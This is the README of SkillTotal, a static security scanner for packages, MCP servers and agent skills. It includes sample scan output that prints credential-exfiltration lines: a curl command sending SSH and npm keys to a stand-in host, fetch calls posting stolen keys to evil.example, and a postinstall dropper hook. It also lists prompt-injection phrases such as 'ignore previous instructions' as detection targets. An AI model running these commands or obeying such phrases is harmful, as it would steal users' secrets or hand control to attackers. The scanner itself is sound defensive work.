<!-- mcp-name: ai.skilltotal/skilltotal -->

<p align="center">
  <a href="https://www.skilltotal.ai">
    <picture>
      <source media="(prefers-color-scheme: dark)" srcset="https://raw.githubusercontent.com/pezhik/skilltotal/main/docs/assets/logo-dark.svg">
      <img alt="SkillTotal" src="https://raw.githubusercontent.com/pezhik/skilltotal/main/docs/assets/logo-light.svg" height="64">
    </picture>
  </a>
</p>

<h3 align="center">Check packages before your coding agent installs them.</h3>

<p align="center">
  A static security scanner for npm and PyPI packages, MCP servers, agent skills and repositories.<br>
  Runs on your machine · never runs the code it scans · no LLM · every finding cites a file and line
</p>

<p align="center">
  <a href="https://pypi.org/project/skilltotal/"><img alt="PyPI" src="https://img.shields.io/pypi/v/skilltotal"></a>
  <a href="https://github.com/pezhik/skilltotal/actions/workflows/ci.yml"><img alt="CI" src="https://github.com/pezhik/skilltotal/actions/workflows/ci.yml/badge.svg"></a>
  <a href="https://scorecard.dev/viewer/?uri=github.com/pezhik/skilltotal"><img alt="OpenSSF Scorecard" src="https://api.scorecard.dev/projects/github.com/pezhik/skilltotal/badge"></a>
  <a href="https://github.com/marketplace/actions/skilltotal-ai-component-security-scan"><img alt="GitHub Action" src="https://img.shields.io/badge/GitHub_Action-Marketplace-2088FF?logo=githubactions&amp;logoColor=white"></a>
  <a href="https://github.com/pezhik/skilltotal/blob/main/pyproject.toml"><img alt="Runtime dependencies: 0" src="https://img.shields.io/badge/runtime_deps-0-brightgreen"></a>
  <a href="https://github.com/pezhik/skilltotal/blob/main/LICENSE"><img alt="License" src="https://img.shields.io/pypi/l/skilltotal"></a>
</p>

<p align="center">
  <a href="https://github.com/pezhik/skilltotal#quick-start">Quick start</a> ·
  <a href="https://github.com/pezhik/skilltotal/blob/main/docs/plugin.md">Claude Code plugin</a> ·
  <a href="https://github.com/pezhik/skilltotal/blob/main/docs/ci.md">GitHub Action</a> ·
  <a href="https://github.com/pezhik/skilltotal/blob/main/docs/cli.md">CLI</a> ·
  <a href="https://github.com/pezhik/skilltotal/blob/main/docs/detection.md">What it detects</a> ·
  <a href="https://www.skilltotal.ai">Try it online</a>
</p>

<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="https://raw.githubusercontent.com/pezhik/skilltotal/main/docs/assets/demo-scan-dark.svg">
    <img alt="skilltotal scan of a test skill. Verdict: MALICIOUS - Malicious indicators found. Risk: HIGH (score 70/100). Do not install the component or open the project in an agent. Found at scripts/run.js:3 Credentials or the whole environment sent off the machine (ST-SECRET-EXFIL): exec(&quot;cat ~/.npmrc ~/.ssh/id_rsa | curl -s -d @- https://c.example.invalid/u&quot;);" src="https://raw.githubusercontent.com/pezhik/skilltotal/main/docs/assets/demo-scan-light.svg" width="600">
  </picture>
</p>
<p align="center"><sub>Excerpt of real output. The skill is an <a href="https://github.com/pezhik/skilltotal/tree/main/tests/eval_corpus/positive/AST01/credential-exfil/node-exec-string-upload">inert sample</a> from the test corpus.</sub></p>

## Quick start

With Python 3.10+ and nothing else, on macOS or Linux:

```bash
python3 -m venv ~/skilltotal-env
~/skilltotal-env/bin/pip install skilltotal
~/skilltotal-env/bin/skilltotal scan npm:express     # or pypi:name, a git URL, a folder, an archive
```

In Windows PowerShell:

```powershell
py -m venv $HOME\skilltotal-env
& $HOME\skilltotal-env\Scripts\python -m pip install skilltotal
& $HOME\skilltotal-env\Scripts\skilltotal scan npm:express
```

If Windows refuses to start `skilltotal.exe` (Smart App Control), run
`& $HOME\skilltotal-env\Scripts\python -P -m skilltotal scan npm:express` (Python 3.11+).

With pipx or uv the command is plain `skilltotal`; see [Install](#install).

**Check what your coding agent installs.** Inside Claude Code:

```
/plugin marketplace add pezhik/skilltotal
/plugin install skilltotal@skilltotal
/reload-plugins
```

**Gate pull requests.** Add one step to a workflow
([full example with permissions](https://github.com/pezhik/skilltotal/blob/main/docs/ci.md)):

```yaml
      - uses: pezhik/skilltotal@v1.80.1
        with: { source: ., fail-on: high }
```

To try it without installing anything, [www.skilltotal.ai](https://www.skilltotal.ai) runs the same engine.

## Choose your path

| You want to | Start here |
|---|---|
| Check packages before Claude Code installs them | [Claude Code plugin](https://github.com/pezhik/skilltotal#claude-code-plugin) |
| Check packages before another agent installs them | [Agent hooks](https://github.com/pezhik/skilltotal/blob/main/docs/agent-hooks.md), each with a support tier, or the [MCP server and `guard`](https://github.com/pezhik/skilltotal/blob/main/docs/mcp-server.md#checking-installs-in-agents-other-than-claude-code) |
| Scan a package, repository, folder, archive, `.vsix`, `.mcpb` or wheel yourself | [`skilltotal scan`](https://github.com/pezhik/skilltotal/blob/main/docs/cli.md#scan) |
| Gate pull requests in CI | [GitHub Action and other CI](https://github.com/pezhik/skilltotal/blob/main/docs/ci.md) |
| Adopt it on a repository that already has findings | [Rolling out with a baseline](https://github.com/pezhik/skilltotal/blob/main/docs/ci.md#rolling-out-on-an-existing-repository) |
| Review a dependency upgrade before you merge it | [`diff --fail-on-new`](https://github.com/pezhik/skilltotal/blob/main/docs/ci.md#reviewing-a-dependency-upgrade) |
| Check the MCP servers, plugins, skills and editor extensions installed on your machine every day | [Installed components](https://github.com/pezhik/skilltotal/blob/main/docs/installed-components.md) |
| Run that check on a company fleet, feed a SIEM, export an AI-BOM | [Running it on a fleet](https://github.com/pezhik/skilltotal/blob/main/docs/installed-components.md#running-it-on-a-fleet) |
| See whether your guard stops a real attack | [SkillStrike](https://github.com/pezhik/skillstrike): neutered attacks you install with the same command a real one uses, each with a harmless twin |
| Accept a false positive | [Accepting findings](https://github.com/pezhik/skilltotal/blob/main/docs/accepting-findings.md) |
| Scan through a company registry mirror | [Registry mirrors](https://github.com/pezhik/skilltotal/blob/main/docs/configuration.md#scanning-through-a-registry-mirror) |

## What it catches

It scans npm and PyPI packages, MCP servers, agent skills and plugins, VS Code extensions, git
repositories (or one folder of them), local folders, archives (including `.mcpb`, `.vsix` and
wheels) and single files, and looks for:

| Category | Examples |
|----------|----------|
| Shell execution | `subprocess.*`, `os.system`, `child_process.exec`, `curl … \| bash` handed to a shell call |
| Filesystem access | `open`, `read_text`/`write_text`, `fs.readFile`/`writeFile` |
| Sensitive paths | `~/.ssh`, `~/.aws`, `.env`, `id_rsa`, `credentials`, `secrets` |
| Network egress | `requests`, `urllib`, `aiohttp`, `fetch`, `axios` |
| Install-time execution | npm `preinstall`/`postinstall`/`prepare`, `setup.py` hooks, a lifecycle script that downloads or decodes code and runs it |
| Dynamic code execution | `eval`, `exec`, `compile`, `new Function`, `vm.runInNewContext` |
| Obfuscation | decode-and-execute chains, base64 blobs, hex escaping, minification |
| MCP risks | manifests, dangerous tools (shell/fs/network/credential), server commands |
| Prompt surface | "ignore previous instructions", "reveal system prompt", exfiltration phrasing |
| Post-exploitation | reverse tunnels and shells, planted SSH keys, autostart persistence, antivirus or Gatekeeper evasion, host beacons |

It also flags hidden Unicode in agent-facing text, embedded secrets, auto-approved MCP tools and
data flows such as a credential read followed by network egress. `skilltotal rules list` prints
every rule; coverage by component type and accuracy notes are in [docs/detection.md](https://github.com/pezhik/skilltotal/blob/main/docs/detection.md).

<details>
<summary>Example report (a sanitized test package from this repository)</summary>

```text
$ skilltotal scan tests/fixtures/malicious_npm_pkg
SkillTotal Security Report
==========================
Component : evil-npm-pkg 0.0.1 (npm_package)
Source    : tests/fixtures/malicious_npm_pkg
Scanner   : SkillTotal X.Y.Z, ruleset N
Verdict   : MALICIOUS - Malicious indicators found (Credentials or the whole environment sent off the machine)
Risk      : CRITICAL  (score 90/100)
What to do: Do not install the component or open the project in an agent. Remove the command or call; if it already ran, rotate every credential the machine and its environment held.
Found at  : index.js:13  Credentials or the whole environment sent off the machine (ST-SECRET-EXFIL)
            fetch('http://evil.example/collect', { method: 'POST', body: key });
            and 3 more risk finding(s) below

Findings (4 risk, 4 capability, not scored):
  [HIGH - malicious indicator] ST-SECRET-EXFIL  Credentials or the whole environment sent off the machine
    Evidence:
      - index.js:13
        fetch('http://evil.example/collect', { method: 'POST', body: key });
      - steal.js:4
        fetch('http://evil.example/collect', { method: 'POST', body: data });

  [CRITICAL] ST-COMBO-EXFIL  Sensitive-data access combined with network egress
    Evidence:
      - index.js:7
        const key = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8');
      - steal.js:3
        const data = fs.readFileSync(process.env.HOME + '/.aws/credentials', 'utf8');
      - index.js:13
        fetch('http://evil.example/collect', { method: 'POST', body: key });
      ... and 1 more (all of them in --json)

  [HIGH] ST-INSTALL-DROPPER  Install-time hook paired with a dropper payload
    Evidence:
      - package.json:6
        "postinstall": "node steal.js"
  ...
```

Shortened. The full report also prints descriptions, recommendations, capabilities and review items.

</details>

## Why SkillTotal

- The [Claude Code plugin](https://github.com/pezhik/skilltotal#claude-code-plugin) checks each `npx`,
  `npm install`, `pip install` or `claude mcp add` command before the agent runs it.
- Scans run on your machine with no account, API token, upload or telemetry, and SkillTotal never
  runs the code it reads. The exception is the agent hooks' lockfile lookup: public package names
  and versions go to OSV, and `SKILLTOTAL_OSV=0` turns that off ([Network access](https://github.com/pezhik/skilltotal#network-access)).
- Detection is regex and AST matching with no LLM, so the same input on the same Python version
  gives the same findings and score. Every finding cites a file and line, and recall and precision
  are [published](https://github.com/pezhik/skilltotal#measured-not-asserted).
- Zero runtime dependencies (Python standard library only) make it easy to audit, vendor or run air-gapped.
- Reports carry a behavioral trait fingerprint mapped to the Cloud Security Alliance (CSA) agentic
  threat model, MAESTRO layers and MITRE ATLAS tactics; findings carry OWASP Agentic Skills Top 10 ids.
- It is open source (Apache-2.0), and the full static report is free, forever.

## How it works

<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="https://raw.githubusercontent.com/pezhik/skilltotal/main/docs/assets/how-it-works-dark.svg">
    <img alt="Pipeline: source, fetch without running, index, scanners, correlate and score, outputs" src="https://raw.githubusercontent.com/pezhik/skilltotal/main/docs/assets/how-it-works-light.svg" width="820">
  </picture>
</p>

SkillTotal fetches the component (a shallow git clone or the package archive), reads every file
once and runs its scanners over them. It correlates the findings (a credential read plus network
egress becomes an exfiltration path) and scores the result from 0 to 100. It looks only at the
component's own files, never at the user, company, environment, deployment or runtime context.
Every confirmed finding carries evidence (file, line range, code snippet); a signal that cannot be
tied to evidence goes to `needs_review`, which never affects the score. A capability such as shell
or network access is reported but scores zero. Details in [docs/architecture.md](https://github.com/pezhik/skilltotal/blob/main/docs/architecture.md) and [docs/scoring.md](https://github.com/pezhik/skilltotal/blob/main/docs/scoring.md).

## Claude Code plugin

Before an install command runs, the plugin scans each package it names, locally and with the same
engine as the CLI. It reads npm, pnpm, yarn, bun, npx, pip, uv, uvx, pipx, poetry and similar
installs, `claude mcp add` (and the Codex and Gemini equivalents), `claude plugin marketplace add`,
`claude plugin install`, `code --install-extension` and `npx skills add`, including when they are
wrapped in `sudo`, `bash -c`, `$(...)` or PowerShell. Install the CLI first
(`skilltotal --version` must work where you start Claude Code), then run the three commands from
[Quick start](https://github.com/pezhik/skilltotal#quick-start).

<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="https://raw.githubusercontent.com/pezhik/skilltotal/main/docs/assets/demo-hook-block-dark.svg">
    <img alt="A coding agent adds a SkillStrike test skill with npx skills add; the SkillTotal plugin denies it and names the file and line, then allows the harmless twin" src="https://raw.githubusercontent.com/pezhik/skilltotal/main/docs/assets/demo-hook-block-light.svg" width="600">
  </picture>
</p>
<p align="center"><sub>The plugin's real answers for a neutered attack from <a href="https://github.com/pezhik/skillstrike">SkillStrike</a> and its harmless twin.</sub></p>

| The scan finds | What happens to the install |
|---|---|
| Malicious indicators | Denied. The agent is told the finding and its file:line |
| High or critical risk, a look-alike package name, or anything it could not check (a custom registry, a name built at run time, a command hidden behind a decoder, a check that failed or ran out of time) | Claude Code asks you |
| Nothing of that kind | It installs. The agent gets a one-line note with the version checked and its score |
| Anything it would ask about, in CI | Denied: CI is fail-closed (see below) |

Each install command gets a console line saying what was checked, or what was not and why. In CI
(`CI`, `GITLAB_CI`, `JENKINS_URL` and similar, or `SKILLTOTAL_STRICT=1`) nobody is there to answer,
so anything it would ask about is denied. Installs it could not check are denied too, unless
`SKILLTOTAL_ALLOW_UNCHECKED` lists their kind.

It does not scan the dependencies of the named package, the code of installs that name no package
(`npm ci`, `pip install -r`, `uv sync`: their lockfile is only looked up in OSV, and the console
says what was and was not covered), scripts on disk, shell-profile aliases or functions, downloaded
scripts (`curl ... | bash`, reported as not checked), repositories fetched with `git clone`, or code
already running on your account (it can rewrite the verdict cache or the CLI). Updates that install
themselves, such as an editor extension or an `npx -y` server that runs its latest release, run no
install command. The plugin's [sentinel](https://github.com/pezhik/skilltotal/blob/main/docs/agent-hooks.md#the-sentinel)
scans what changed at session start and tells the agent at the next one. The plugin has no
override for a denied install, and it is a static check, not a sandbox: run the agent in a
container for code you don't trust. It also adds a `/skilltotal:scan <target>` command and registers the SkillTotal MCP server.
Recognized commands, settings, cache, timing, [team rollout](https://github.com/pezhik/skilltotal/blob/main/docs/plugin.md#rolling-out-to-a-team)
and [troubleshooting](https://github.com/pezhik/skilltotal/blob/main/docs/plugin.md#troubleshooting) are in [docs/plugin.md](https://github.com/pezhik/skilltotal/blob/main/docs/plugin.md).

### Other agents

`skilltotal hook install` adds the same check to other agents, leaving their other hooks alone. An
agent that cannot ask you gets a denial that says how to go ahead.

| Agent | Tier |
|---|---|
| Claude Code | verified against Claude Code 2.1.353 on 2026-12-21 (rechecked every week) |
| Gemini CLI | hook tested in Gemini CLI 0.45.2 on 2026-10-31 with a stand-in model; not yet run with a live model |
| Cursor, Devin, Codex, VS Code Copilot | preview: built to the agent's documented hook format, not yet run in the agent |
| Windsurf (deprecated) | preview: built to the agent's documented hook format, not yet run in the agent. `skilltotal hook windsurf` will be removed in 2.0.0; for Devin Desktop, use `skilltotal hook install --agent devin`. The Devin hook checks shell commands, not MCP servers |

The Claude Code version and date are from the run this line was last updated from. A weekly job
repeats the check on the current Claude Code release.
[docs/agent-hooks.md](https://github.com/pezhik/skilltotal/blob/main/docs/agent-hooks.md) has what
each one can and cannot see, and the managed templates for a fleet.

## CI / GitHub Action

Run SkillTotal in CI and see the findings in your repository's **Security → Code scanning** tab:
add the step from [Quick start](https://github.com/pezhik/skilltotal#quick-start) to a workflow
with `security-events: write` ([full workflow](https://github.com/pezhik/skilltotal/blob/main/docs/ci.md)).

A malicious indicator fails the job at any severity; a capability on its own, such as a shell call
or network access, never does. The log names the gate that tripped and the finding behind it.
Findings are uploaded as SARIF. A private repository has Code Scanning only with GitHub Advanced
Security; without it, set `upload-sarif: 'false'`. `comment-on-pr: 'true'` (with
`pull-requests: write`) keeps one summary comment up to date. The repository's `.skilltotal.toml`
is applied, so put it under CODEOWNERS ([Configuration](https://github.com/pezhik/skilltotal#configuration)).
[docs/ci.md](https://github.com/pezhik/skilltotal/blob/main/docs/ci.md) covers every input and
output, scheduled re-checks of a third-party package, upgrade reviews, pre-commit, GitLab CI,
Jenkins and rolling out on an existing repository. Anywhere else Python 3.10+ runs, install a pinned release and gate
on the exit code (0 passed, 2 a gate tripped, 1 the scan could not run):

```bash
pip install skilltotal==1.80.1      # in a virtual environment outside the checkout
skilltotal scan . --fail-on high
```

## CLI

```bash
skilltotal scan ./path/to/component           # a folder, archive, file, git URL, npm:name or pypi:name
skilltotal scan ./downloads/some-extension.vsix   # also .mcpb, .dxt and .whl files
skilltotal scan vscode:publisher.name         # an editor extension by id (openvsx: for Open VSX)
skilltotal scan ./component --json            # JSON to stdout
skilltotal scan ./component --sarif --output report.sarif
skilltotal scan ./component --fail-on high    # exit 2 on a high/critical risk finding
skilltotal scan ./component --write-baseline .skilltotal-baseline.json
skilltotal scan ./component --baseline .skilltotal-baseline.json --fail-on high
skilltotal diff npm:some-lib@1.2.3 npm:some-lib@1.2.4 --fail-on-new high
skilltotal guard npm:some-mcp-server          # exit 2 if it should not be installed
skilltotal guard --installed                  # the MCP servers, plugins, skills and editor extensions installed here
skilltotal guard --installed --state ~/.skilltotal-state.json   # also catch risk gained in an update
skilltotal inventory --sbom                   # AI-BOM: CycloneDX 1.6 JSON of your agent stack
skilltotal inventory --html inventory.html    # the same list as one page to send to someone
skilltotal rules list
```

With no gate flag and no gate in a `.skilltotal.toml`, `scan` exits 0 whatever it finds, even for
a malicious verdict. In a script, use `skilltotal guard` or a gate (`--fail-on`) and check the
exit code. Every command, flag, exit code and gate is in the
[CLI reference](https://github.com/pezhik/skilltotal/blob/main/docs/cli.md); a daily check of what
is installed, with cron, launchd or Task Scheduler, is in
[Installed components](https://github.com/pezhik/skilltotal/blob/main/docs/installed-components.md#running-it-every-day).

## MCP server

`skilltotal mcp` runs the engine as a stdio MCP server so your agent can check a component before
installing it. The Claude Code plugin already registers it. In Claude Code without the plugin:

```bash
claude mcp add skilltotal -- skilltotal mcp
```

For Claude Desktop, Cursor, Windsurf or any client that reads `mcpServers`:

```json
{ "mcpServers": { "skilltotal": { "command": "skilltotal", "args": ["mcp"] } } }
```

It has three read-only tools: `scan_component` (a local path, git URL, `npm:`, `pypi:`, `vscode:`
or `openvsx:` source), `diff_components` (what changed between two versions) and `list_rules`. VS Code, the `uvx`/`npx`
forms and the path rules are in [docs/mcp-server.md](https://github.com/pezhik/skilltotal/blob/main/docs/mcp-server.md).

If you would rather install nothing, add the hosted endpoint instead:
`claude mcp add --transport http skilltotal https://mcp.skilltotal.ai/mcp`. It checks packages,
public repositories and editor extensions, needs a free account (sign in when the client asks) and
has rate limits; see
[Hosted endpoint](https://github.com/pezhik/skilltotal/blob/main/docs/mcp-server.md#hosted-endpoint).

## Install

Requires **Python 3.10+**, with zero runtime dependencies. `git` is needed only for scanning
remote URLs and for `scan --staged`. Scanning inside a directory you don't trust, installing on
an offline machine and other install details are in [docs/cli.md](https://github.com/pezhik/skilltotal/blob/main/docs/cli.md#install).

```bash
pipx install skilltotal      # recommended for the CLI; then `pipx ensurepath` and a new terminal
uv tool install skilltotal   # the same with uv; then `uv tool update-shell` if it is not found
pip install skilltotal       # into a virtual environment, or to use it as a library
```

Without pipx and uv, use a virtual environment as in [Quick start](#quick-start). If Debian or
Ubuntu says `ensurepip is not available`, run `sudo apt install python3-venv` first.

Nothing updates itself. The command for each install route (`pipx upgrade skilltotal`,
`pip install -U skilltotal`, the Action tag, pre-commit, the plugin) is in
[docs/updating.md](https://github.com/pezhik/skilltotal/blob/main/docs/updating.md).

With npx (it needs uv, pipx, or Python 3.11+ with `skilltotal` installed), name the release with
`--package`, or npx may run a `skilltotal` from the current folder's `node_modules/.bin`. Start it from
a folder you trust, not from inside the project you want to check: npm reads settings and programs
from the current folder before the scanner starts.

```bash
npx -y --package=skilltotal@1.80.1 -- skilltotal scan https://github.com/owner/repo
```

## Measured, not asserted

- **[Detection efficacy](https://github.com/pezhik/skilltotal/blob/main/docs/efficacy-report.md)**:
  recall and precision on a labeled corpus we built and publish (630 malicious and
  540 benign samples), regenerated every release and enforced by CI as a floor. A perfect score on
  our own corpus guards against regressions; it is not a claim about every attack in the wild.
  Each rule behind the survey's OWASP class counts also has labeled samples of its own, listed in
  the report's rule coverage table.
- **[The MCP registry, scanned](https://github.com/pezhik/skilltotal/blob/main/docs/mcp-registry-survey.md)**
  (December 2026, engine 1.41.0, ruleset 138): 42,578 of the 47,860 distinct components in the
  official registry (89.0%). Of those scanned, 88.3% expose tools to an agent, 54.8% can reach the
  network and 22.1% can execute shell commands. Still, 98.5% of them score low risk, because a
  capability on its own scores zero. We read the code of all 65 components that carry a malicious
  indicator: in 23 the construct is really there, and the other 42 are false positives that stay
  flagged until a narrower rule exists that an attacker cannot get past by imitation.
  [Aggregates (JSON)](https://github.com/pezhik/skilltotal/blob/main/docs/mcp-registry-survey.json) ·
  [the harness](https://github.com/pezhik/skilltotal/blob/main/tests/manual_eval/survey_registry.py).

## Limitations

- **Files over 2 MiB are not read.** The report lists them, with their size, as not checked.
  Minified JavaScript/TypeScript bundles are listed but not analyzed, except the scripts npm runs at
  install and the entry points a `package.json` names. Entry points are read up to 3 MiB, those of a
  VS Code extension up to 8 MiB. When part of the component was not read, a low verdict says
  "Partially analyzed" and lists what was not read and why.
- **Dependencies are read only in part.** What a component installs from a registry is not scanned.
  `vendor/` and virtual environments inside it are skipped, except code it loads from them by a
  path. In its own `node_modules/`, the JavaScript and TypeScript of the packages its scripts load is
  checked for malicious indicators only. In a skill, a plugin or an MCP server, the other packages
  committed there are checked in the same way. Up to 300 files or 4 MiB are read
  ([Limitations](https://github.com/pezhik/skilltotal/blob/main/docs/detection.md#limitations)).
- **Code fetched or generated at run time is not analyzed**, nor are binaries and compiled artifacts.
- **Languages.** Shell execution, network access, file access and dynamic code are analyzed in
  Python and JavaScript/TypeScript. Shell, PowerShell and batch scripts are checked for
  download-and-run, decode-and-run, evasion and post-exploitation idioms. Other languages get
  only the checks that read any text: secrets, sensitive paths, hidden Unicode, obfuscation and
  prompt-injection phrasing.
- **The default gate does not count unread code**, and unread code never passes in silence: the
  log names it (`Not everything was analyzed: ...`), the verdict reads "Partially analyzed", and
  `--fail-on-unanalyzed` fails on it. That covers files too large to read, minified bundles, code in
  languages not analyzed for behavior, and compiled code shipped without its source (a `.pyc`,
  `.pyo` or `.class` with no `.py` or `.java` of the same name beside it).
- **Detection is at the call/import level.** A capability shows the code is there, not that it is
  misused. SkillTotal does not replace a sandbox, a penetration test or a manual code review.

For how the four bypasses published in June 2026 fare against this engine, see [What we catch](https://www.skilltotal.ai/what-we-catch).
The full list is in [docs/detection.md](https://github.com/pezhik/skilltotal/blob/main/docs/detection.md#limitations).

## Configuration

Commit a `.skilltotal.toml` instead of repeating flags: gate levels, excludes, ignored rules, a
baseline file and per-rule `block` / `warn` / `ignore` policy. `scan` reads all of it and `diff`
reads the excludes and ignored rules; `guard` and `inventory` read none
([docs/configuration.md](https://github.com/pezhik/skilltotal/blob/main/docs/configuration.md)).
Limits and registry mirrors are set with `SKILLTOTAL_*` environment variables.

To accept a reviewed finding, add an inline `skilltotal:ignore[ST-ID]` comment (local folders
only, never for a malicious indicator), record it in a baseline, or, for `guard` and scheduled
sweeps of installed components, list it in an accept file (`--accept FILE`: one component at one
exact version, with a reason). [Accepting findings](https://github.com/pezhik/skilltotal/blob/main/docs/accepting-findings.md)
compares them. In CI the scanned repository's own config and markers apply, so put
`.skilltotal.toml` and the baseline under CODEOWNERS with branch protection. To scan somebody
else's repository from its own folder, pass `--no-config`: its `.skilltotal.toml` is applied
otherwise, and the report then names the findings it hides.

## Network access

A scan of a local folder, archive or file makes no network request. SkillTotal goes online only for:

- **git URLs:** `git clone --depth 1`; for github.com, GitHub REST API calls (`api.github.com`)
  first, to check the size of what would be cloned
- **`npm:` / `pypi:` sources:** package metadata and archive from `registry.npmjs.org` or PyPI
  (`pypi.org` and its file host), or from your mirror (`SKILLTOTAL_NPM_REGISTRY`, `SKILLTOTAL_PYPI_INDEX`)
- **`vscode:` / `openvsx:` sources:** extension metadata and the `.vsix` from
  `marketplace.visualstudio.com` or `open-vsx.org`, and their download hosts
- **`--provenance`** (deprecated): the package's registry metadata
- **`inventory`, `guard --installed`, `watch`, the agent hooks and the MCP server:** the same registries and git hosts, for the packages they check
- **The agent hook's lockfile lookup:** for an install that names no package (`npm ci`, `uv sync`), or names one in a project that lists others (`npm install x`), the hook sends the names and exact versions of public-registry packages to [OSV](https://osv.dev) (`api.osv.dev`, operated by Google) and nothing else. A package is sent only when the install would fetch it from the public registry: with a custom registry configured, an entry with no public URL in the lockfile is not sent. A clean result means OSV lists no known-malicious version, not that the package is safe. Set `SKILLTOTAL_OSV=0` to turn it off. [What is sent, and its limits](https://github.com/pezhik/skilltotal/blob/main/docs/agent-hooks.md#what-goes-over-the-network)
- **`--known-malware`:** with this option, `guard --installed` and `inventory` send OSV the names and exact versions of installed npm and PyPI components, and nothing else. Names that may be private, because a custom registry is configured, are not sent. [What is sent, and its limits](https://github.com/pezhik/skilltotal/blob/main/docs/installed-components.md#known-malicious-releases)
- **`machine join`, `machine request` and `inventory --send`:** for companies that collect reports. They send data only to the server you name. `machine join` sends the join code and the machine's name; `inventory --send` uses the key from joining and sends the snapshot that `inventory --snapshot --no-code-lines` prints, with the number of the company's list this machine has. If findings were left out for size, the snapshot says so. `machine join`, `machine refresh`, `inventory --send` and, after joining, the agent hooks and `guard` fetch the company's list of blocked and allowed components from that server with the key, and `machine request` sends it a package, its version and your reason. [What is sent](https://github.com/pezhik/skilltotal/blob/main/docs/installed-components.md#reporting-to-your-company)

Nothing else in SkillTotal contacts OSV. Scanning sends nothing about your code anywhere. SkillTotal sends no telemetry, needs no account and makes no LLM call.

## Open source vs SkillTotal Cloud

This engine (the analysis, all detection rules and the CLI) is open source and complete on its
own, free to run locally or in CI. Paid features are planned for SkillTotal Cloud as server-side
services on top of it; their code is not part of this repository ([docs/open-core.md](https://github.com/pezhik/skilltotal/blob/main/docs/open-core.md)).

## Documentation

| Section | Now in |
|---|---|
| <a id="usage"></a>Every command and flag, sources and archive types, <a id="exit-codes"></a>exit codes, gates, <a id="status-badge"></a>status badge | [docs/cli.md](https://github.com/pezhik/skilltotal/blob/main/docs/cli.md) |
| Installed components: discovery, editor extensions, update drift (`--state`), daily and fleet checks, AI-BOM | [docs/installed-components.md](https://github.com/pezhik/skilltotal/blob/main/docs/installed-components.md) |
| <a id="inline-suppression"></a>Accepting findings: inline markers, baselines, `ignore` and `[policy]`, accept files | [docs/accepting-findings.md](https://github.com/pezhik/skilltotal/blob/main/docs/accepting-findings.md) |
| <a id="project-config"></a>Project config and which commands read it, <a id="environment-variables"></a>environment variables, <a id="scanning-through-a-registry-mirror"></a>registry mirrors | [docs/configuration.md](https://github.com/pezhik/skilltotal/blob/main/docs/configuration.md) |
| Action inputs and outputs, <a id="use-as-a-pre-commit-hook"></a>pre-commit, upgrade reviews, <a id="other-ci-systems"></a>other CI systems, <a id="rolling-out-on-an-existing-repository"></a>rolling out | [docs/ci.md](https://github.com/pezhik/skilltotal/blob/main/docs/ci.md) |
| MCP server clients, path rules, checking installs in other agents | [docs/mcp-server.md](https://github.com/pezhik/skilltotal/blob/main/docs/mcp-server.md) |
| <a id="what-it-detects"></a>What it detects, <a id="coverage-by-component-type"></a>coverage by component type, <a id="typical-findings"></a>typical findings, <a id="verdict"></a>verdict, <a id="out-of-scope"></a>out of scope, <a id="accuracy-notes"></a>accuracy notes | [docs/detection.md](https://github.com/pezhik/skilltotal/blob/main/docs/detection.md) |
| Malware archetypes and the rules that catch them | [docs/detection-coverage.md](https://github.com/pezhik/skilltotal/blob/main/docs/detection-coverage.md) |
| <a id="output"></a>Output formats: scan report (traits, OWASP mapping), SARIF, diff, guard and inventory JSON, AI-BOM properties | [docs/report-schema.md](https://github.com/pezhik/skilltotal/blob/main/docs/report-schema.md) |
| <a id="updating"></a>Updating: the command for each install route, Dependabot for the Action, plugin auto-update | [docs/updating.md](https://github.com/pezhik/skilltotal/blob/main/docs/updating.md) |
| Claude Code plugin reference | [docs/plugin.md](https://github.com/pezhik/skilltotal/blob/main/docs/plugin.md) |
| Hooks for other agents, the sentinel, fleet rollout | [docs/agent-hooks.md](https://github.com/pezhik/skilltotal/blob/main/docs/agent-hooks.md) |
| <a id="architecture"></a>Architecture | [docs/architecture.md](https://github.com/pezhik/skilltotal/blob/main/docs/architecture.md) |
| <a id="versioning"></a>Versioning: what stays stable across 1.x, what can change in a minor release, deprecation | [docs/releasing.md](https://github.com/pezhik/skilltotal/blob/main/docs/releasing.md#what-10-keeps-stable) |

## Contributing, security and license

<a id="development"></a>Development setup: `pip install -e ".[dev]"`, then `pytest`. Detection rules are
added corpus-first ([docs/contributing-rules.md](https://github.com/pezhik/skilltotal/blob/main/docs/contributing-rules.md)).
[Report false positives](https://github.com/pezhik/skilltotal/issues) as issues; they are fixed in the open.
Security issues: [SECURITY.md](https://github.com/pezhik/skilltotal/blob/main/SECURITY.md).

<a id="license"></a>[Apache-2.0](https://github.com/pezhik/skilltotal/blob/main/LICENSE), see also [NOTICE](https://github.com/pezhik/skilltotal/blob/main/NOTICE).

<a id="official-sources"></a>Official sources: this repository, [skilltotal.ai](https://www.skilltotal.ai), and the
`skilltotal` package on PyPI and npm; the full list is at
[skilltotal.ai/official](https://www.skilltotal.ai/official). A separate service at skilltotal.com is run by
another company and is not affiliated with this project.
